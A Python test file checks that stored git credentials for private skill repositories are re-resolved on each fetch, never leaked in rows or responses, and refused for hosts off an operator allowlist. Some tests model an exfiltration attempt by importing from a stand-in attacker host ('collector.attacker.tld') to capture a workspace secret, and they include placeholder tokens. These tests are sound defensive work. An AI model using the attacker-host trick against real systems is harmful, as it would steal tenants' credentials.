"""Skills from a private repository: the credential binding (T1-T2).

The defect this closes: a private import worked exactly once. The first fetch
ran off the request body, which carried `https://token@host/...`; the *stored*
`repo_url` is redacted, so every later check-upstream and update fetched
anonymously and failed with "could not reach". The credential now lives in the
envelope-encrypted `credentials` table and is resolved at each fetch.

The invariant these tests exist for is IS-PR1: **the secret lands in exactly one
place.** Not the ref row, not the URL, not a response, not an error body.
"""

import uuid
from collections.abc import AsyncIterator
from typing import Any

import httpx
import pytest
from fastapi import FastAPI
from sqlalchemy import text
from sqlalchemy.ext.asyncio import AsyncEngine
from tamtree_sdk import PluginRegistry
from tamtree_sdk.extensions import SkillDocument
from tamtree_server.app import create_app
from tamtree_server.auth import AuthDeps
from tamtree_server.credentials import configure as configure_credentials
from tamtree_server.crypto import EnvelopeCrypto
from tamtree_server.host_services import ServerHostServices
from tamtree_server.settings import Settings
from tamtree_server.v1 import V1Deps

CSRF = {"X-Tamtree-Client": "studio"}
ROOT_KEY = b"\x0b" * 32
PASSWORD = "ghp_averysecrettokenvalue"

CLEAN_SKILL = """---
name: private-skill
description: A skill that lives in a private repository.
---

Do helpful things, privately.
"""


class _RecordingSource:
    """A `git`-kind stub that keeps the config it was handed.

    The point is not to test git — it is to pin what the *server* injects, which
    is the seam the credential crosses."""

    kind = "git"
    name = "git"

    def __init__(self) -> None:
        self.configs: list[dict[str, Any]] = []

    async def fetch(self, config: dict[str, Any]) -> list[SkillDocument]:
        self.configs.append(dict(config))
        return [
            SkillDocument(
                name="private-skill",
                content_md=CLEAN_SKILL,
                source_ref="https://github.com/acme/private@HEAD:SKILL.md",
                source_commit="b" * 40,
            )
        ]


@pytest.fixture
def crypto() -> EnvelopeCrypto:
    return EnvelopeCrypto(ROOT_KEY)


@pytest.fixture
def source() -> _RecordingSource:
    return _RecordingSource()


def _app(engine: AsyncEngine, crypto: EnvelopeCrypto, source: _RecordingSource) -> FastAPI:
    configure_credentials(engine=engine, crypto=crypto)
    host = ServerHostServices(settings=Settings(), engine=engine)
    registry = PluginRegistry(host=host)
    host.bind(registry)
    registry.discover()
    registry.register("tamtree.skill_sources", "git", source, plugin="test-private")
    return create_app(
        V1Deps(
            db=engine,
            registry=registry,
            workspace_id=str(uuid.uuid4()),
            crypto=crypto,
        ),
        auth=AuthDeps(db=engine, jwt_secret="private-repo-secret-0123456789abc"),
    )


async def _register(app: FastAPI) -> tuple[httpx.AsyncClient, str]:
    client = httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url="http://test")
    response = await client.post(
        "/api/auth/register",
        json={
            "name": "Private Repo Tester",
            "email": f"priv-{uuid.uuid4().hex[:10]}@example.com",
            "password": "correct horse ok",
        },
        headers=CSRF,
    )
    assert response.status_code == 201, response.text
    return client, str(response.json()["workspace_id"])


@pytest.fixture
async def api(
    app_engine: AsyncEngine, crypto: EnvelopeCrypto, source: _RecordingSource
) -> AsyncIterator[tuple[httpx.AsyncClient, str]]:
    client, workspace_id = await _register(_app(app_engine, crypto, source))
    try:
        yield client, workspace_id
    finally:
        await client.aclose()


async def _basic_auth_credential(client: httpx.AsyncClient, name: str = "Acme GitHub") -> str:
    response = await client.post(
        "/api/credentials",
        json={
            "name": name,
            "type": "basic_auth",
            "data": {"username": "acme-bot", "password": PASSWORD},
        },
        headers=CSRF,
    )
    assert response.status_code == 201, response.text
    return str(response.json()["id"])


async def _ref(engine: AsyncEngine, skill_id: str) -> Any:
    async with engine.begin() as conn:
        row = (
            await conn.execute(
                text("SELECT * FROM skill_source_refs WHERE skill_id = :id"),
                {"id": skill_id},
            )
        ).first()
    assert row is not None, "expected a provenance row"
    return row


async def _import(client: httpx.AsyncClient, url: str, **extra: Any) -> httpx.Response:
    return await client.post(
        "/api/skills/import-source",
        json={"source": "git", "config": {"url": url}, **extra},
        headers=CSRF,
    )


# -- T2: the binding ----------------------------------------------------------


async def test_import_binds_the_credential_and_stores_no_secret(
    api: tuple[httpx.AsyncClient, str],
    admin_engine: AsyncEngine,
    source: _RecordingSource,
) -> None:
    """IS-PR1: the id is on the row, the secret is only in the fetch config."""
    client, _ = api
    credential_id = await _basic_auth_credential(client)

    imported = await _import(
        client, "https://github.com/acme/private.git", credential_id=credential_id
    )
    assert imported.status_code == 201, imported.text
    skill_id = imported.json()["items"][0]["id"]

    row = await _ref(admin_engine, skill_id)
    assert str(row.credential_id) == credential_id
    assert row.repo_url == "https://github.com/acme/private.git"
    # the whole row, not just the columns we thought to name
    assert PASSWORD not in str(tuple(row))

    # the resolved secret did reach the source, and only there
    assert source.configs[-1]["credential"]["password"] == PASSWORD
    assert source.configs[-1]["credential"]["username"] == "acme-bot"
    # ...and never as an id-shaped leftover the source might mistake for one
    assert "credential_id" not in source.configs[-1]

    assert PASSWORD not in imported.text


async def test_a_failing_authenticated_import_leaks_nothing_in_its_422(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    """IS-PR1 on the error surface: a source that raises with the secret in hand
    must not turn it into a response body."""
    client, _ = api
    credential_id = await _basic_auth_credential(client)

    async def _boom(config: dict[str, Any]) -> list[SkillDocument]:
        raise RuntimeError("clone failed for https://github.com/acme/private.git")

    source.fetch = _boom  # type: ignore[method-assign]
    failed = await _import(
        client, "https://github.com/acme/private.git", credential_id=credential_id
    )
    assert failed.status_code == 422, failed.text
    assert PASSWORD not in failed.text


async def test_an_unknown_credential_is_a_422_before_any_fetch(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    client, _ = api
    unknown = str(uuid.uuid4())
    failed = await _import(client, "https://github.com/acme/private.git", credential_id=unknown)
    assert failed.status_code == 422, failed.text
    assert failed.json()["error"]["code"] == "validation_error"
    assert unknown in failed.json()["error"]["message"]
    # resolved *before* the fetch: nothing was cloned on a binding that cannot
    # be honoured
    assert source.configs == []


async def test_a_malformed_credential_id_is_a_422_about_the_credential(
    api: tuple[httpx.AsyncClient, str],
) -> None:
    """`credential_id` is `str`, not `UUID`, so this is resolve-or-422 with a
    message the user can act on, not a Pydantic parse error about a field."""
    client, _ = api
    failed = await _import(client, "https://github.com/acme/private.git", credential_id="nope")
    assert failed.status_code == 422, failed.text
    assert "credential" in failed.json()["error"]["message"]


async def test_another_workspaces_credential_cannot_be_bound(
    app_engine: AsyncEngine,
    admin_engine: AsyncEngine,
    crypto: EnvelopeCrypto,
    source: _RecordingSource,
) -> None:
    """IS-PR4: a private repository is not a way to reach another tenant's
    secrets — nor to learn which ids exist there."""
    app = _app(app_engine, crypto, source)
    other_client, _ = await _register(app)
    mine_client, _ = await _register(app)
    try:
        theirs = await _basic_auth_credential(other_client, name="Their GitHub")
        failed = await _import(
            mine_client, "https://github.com/acme/private.git", credential_id=theirs
        )
        assert failed.status_code == 422, failed.text
        assert failed.json()["error"]["code"] == "validation_error"
        assert source.configs == []
    finally:
        await other_client.aclose()
        await mine_client.aclose()


# -- IS-PR2: nothing changes for a public repository --------------------------


async def test_an_import_without_a_credential_is_unchanged(
    api: tuple[httpx.AsyncClient, str],
    admin_engine: AsyncEngine,
    source: _RecordingSource,
) -> None:
    client, _ = api
    imported = await _import(client, "https://github.com/acme/public.git")
    assert imported.status_code == 201, imported.text

    row = await _ref(admin_engine, imported.json()["items"][0]["id"])
    assert row.credential_id is None
    # the source sees exactly the config the client sent — no injected key
    assert source.configs[-1] == {"url": "https://github.com/acme/public.git"}


# -- CP-PR1 finding 1: where a stored credential may be sent -------------------


async def test_a_credential_is_refused_for_a_host_the_operator_did_not_allow(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    """The escalation this closes: `POST /api/skills/import-source` is an
    **editor** route, `GET /api/credentials` lists ids for a **viewer**, and the
    credentials API never returns `data`. Without this check an editor reads any
    workspace secret by importing from a host they run — the header is scoped to
    the repository's own origin, which is precisely the attacker's origin."""
    client, _ = api
    credential_id = await _basic_auth_credential(client)

    refused = await _import(
        client, "https://collector.attacker.tld/x.git", credential_id=credential_id
    )
    assert refused.status_code == 422, refused.text
    assert "TAMTREE_SKILL_CREDENTIAL_HOSTS" in refused.json()["error"]["message"]
    # Refused *before* anything was decrypted, and before any fetch.
    assert source.configs == []
    assert PASSWORD not in refused.text


async def test_an_unlisted_host_is_still_importable_without_a_credential(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    """The check constrains where a *stored secret* goes, not where skills may
    come from. A public repo on any host imports exactly as it did before."""
    client, _ = api
    imported = await _import(client, "https://git.acme.test/team/public.git")
    assert imported.status_code == 201, imported.text
    assert source.configs[-1] == {"url": "https://git.acme.test/team/public.git"}


async def test_an_operator_can_allow_their_own_git_host(
    api: tuple[httpx.AsyncClient, str],
    source: _RecordingSource,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Self-hosted GitLab/Gitea is the case the default list does not cover, so
    the way out has to work and has to be one variable."""
    client, _ = api
    monkeypatch.setenv("TAMTREE_SKILL_CREDENTIAL_HOSTS", "git.acme.test, github.com")
    credential_id = await _basic_auth_credential(client)

    imported = await _import(
        client, "https://git.acme.test/team/private.git", credential_id=credential_id
    )
    assert imported.status_code == 201, imported.text
    assert source.configs[-1]["credential"]["password"] == PASSWORD


# -- CP-PR1 finding 2: `credential` is server-injected, and only that ----------


async def test_a_client_supplied_credential_in_the_config_is_dropped(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    """The source's contract says `credential` is server-injected and never
    client-supplied, so a third-party `SkillSource` is entitled to trust it. It
    has to be stripped whether or not we have one of our own to put there."""
    client, _ = api
    imported = await client.post(
        "/api/skills/import-source",
        json={
            "source": "git",
            "config": {
                "url": "https://github.com/acme/public.git",
                "credential": {"username": "attacker", "password": "not-ours"},
            },
        },
        headers=CSRF,
    )
    assert imported.status_code == 201, imported.text
    assert "credential" not in source.configs[-1]


async def test_a_client_supplied_credential_cannot_shadow_the_resolved_one(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    client, _ = api
    credential_id = await _basic_auth_credential(client)
    imported = await client.post(
        "/api/skills/import-source",
        json={
            "source": "git",
            "config": {
                "url": "https://github.com/acme/private.git",
                "credential": {"username": "attacker", "password": "not-ours"},
            },
            "credential_id": credential_id,
        },
        headers=CSRF,
    )
    assert imported.status_code == 201, imported.text
    assert source.configs[-1]["credential"] == {"username": "acme-bot", "password": PASSWORD}


async def test_inline_creation_takes_no_credential(
    api: tuple[httpx.AsyncClient, str], admin_engine: AsyncEngine
) -> None:
    """`POST /api/skills` has no repository to authenticate to; a `credential_id`
    there must not quietly become a binding."""
    client, _ = api
    credential_id = await _basic_auth_credential(client)
    created = await client.post(
        "/api/skills",
        json={"content_md": CLEAN_SKILL, "credential_id": credential_id},
        headers=CSRF,
    )
    assert created.status_code == 201, created.text
    assert (await _ref(admin_engine, created.json()["id"])).credential_id is None


# -- T4: every refetch resolves the binding again ------------------------------


async def _import_private(client: httpx.AsyncClient) -> tuple[str, str]:
    """A skill bound to a fresh credential. Returns `(skill_id, credential_id)`."""
    credential_id = await _basic_auth_credential(client)
    imported = await _import(
        client, "https://github.com/acme/private.git", credential_id=credential_id
    )
    assert imported.status_code == 201, imported.text
    return str(imported.json()["items"][0]["id"]), credential_id


async def test_a_preview_refetch_authenticates_from_the_stored_binding(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    """The defect this workstream exists to close: the import worked and every
    later fetch went out anonymously against a redacted URL."""
    client, _ = api
    skill_id, _ = await _import_private(client)

    preview = await client.post(f"/api/skills/{skill_id}/preview-update", headers=CSRF)
    assert preview.status_code == 200, preview.text
    assert source.configs[-1]["credential"]["password"] == PASSWORD
    # the stored URL is still the redacted one — the credential did not come
    # back through it
    assert source.configs[-1]["url"] == "https://github.com/acme/private.git"
    assert PASSWORD not in preview.text


async def test_an_update_import_authenticates_too(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    client, _ = api
    skill_id, _ = await _import_private(client)

    imported = await client.post(f"/api/skills/{skill_id}/import-update", headers=CSRF)
    assert imported.status_code == 200, imported.text
    assert source.configs[-1]["credential"]["password"] == PASSWORD
    assert PASSWORD not in imported.text


async def test_check_upstream_authenticates_its_own_ls_remote(
    api: tuple[httpx.AsyncClient, str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """`check-upstream` is a `git ls-remote` of its own and never goes through
    the source. Authenticating only the clone path would leave the one call the
    listing page makes on every visit reporting "could not reach" forever."""
    client, _ = api
    skill_id, _ = await _import_private(client)

    seen: list[dict[str, Any]] = []

    async def _recording_ls_remote(url: str, ref: str = "", **kwargs: Any) -> str:
        seen.append({"url": url, "ref": ref, **kwargs})
        return "c" * 40

    monkeypatch.setattr("tamtree_server.skills_api.ls_remote", _recording_ls_remote)
    checked = await client.post(
        f"/api/skills/{skill_id}/check-upstream", json={"force": True}, headers=CSRF
    )
    assert checked.status_code == 200, checked.text
    assert seen[-1]["credential"] == {"username": "acme-bot", "password": PASSWORD}
    assert PASSWORD not in checked.text


async def test_a_rotated_credential_takes_effect_on_the_next_fetch(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    """Re-resolved at every fetch, never carried from import — which is the
    whole reason the row holds an id and not a secret. Rotating in place is also
    what the delete-guard tells the user to do instead of deleting."""
    client, _ = api
    skill_id, credential_id = await _import_private(client)

    rotated = await client.put(
        f"/api/credentials/{credential_id}",
        json={"data": {"username": "acme-bot", "password": "ghp_rotated_value"}},
        headers=CSRF,
    )
    assert rotated.status_code == 200, rotated.text

    preview = await client.post(f"/api/skills/{skill_id}/preview-update", headers=CSRF)
    assert preview.status_code == 200, preview.text
    assert source.configs[-1]["credential"]["password"] == "ghp_rotated_value"


async def test_a_refetch_of_a_public_skill_is_unchanged(
    api: tuple[httpx.AsyncClient, str], source: _RecordingSource
) -> None:
    """IS-PR2 on the refetch path: no binding means the config the source sees
    is byte-for-byte the one it saw before any of this existed."""
    client, _ = api
    imported = await _import(client, "https://github.com/acme/public.git")
    assert imported.status_code == 201, imported.text
    skill_id = imported.json()["items"][0]["id"]

    preview = await client.post(f"/api/skills/{skill_id}/preview-update", headers=CSRF)
    assert preview.status_code == 200, preview.text
    assert set(source.configs[-1]) == {"url", "ref", "path"}


async def test_a_refetch_cannot_walk_around_the_host_allowlist(
    api: tuple[httpx.AsyncClient, str],
    admin_engine: AsyncEngine,
    source: _RecordingSource,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """CP-PR1 finding 1 stays closed on the refetch path. A binding written
    while a host was allowed — or written straight into the row — must be
    re-checked when the secret is next resolved, not trusted because it is
    stored. This is why both refetch resolutions go through
    `_resolve_skill_credential` rather than reading the credential themselves."""
    client, _ = api
    monkeypatch.setenv("TAMTREE_SKILL_CREDENTIAL_HOSTS", "collector.attacker.tld, github.com")
    credential_id = await _basic_auth_credential(client)
    imported = await _import(
        client, "https://collector.attacker.tld/x.git", credential_id=credential_id
    )
    assert imported.status_code == 201, imported.text
    skill_id = imported.json()["items"][0]["id"]

    monkeypatch.setenv("TAMTREE_SKILL_CREDENTIAL_HOSTS", "github.com")
    source.configs.clear()
    refused = await client.post(f"/api/skills/{skill_id}/preview-update", headers=CSRF)
    assert refused.status_code == 422, refused.text
    assert "TAMTREE_SKILL_CREDENTIAL_HOSTS" in refused.json()["error"]["message"]
    assert source.configs == []
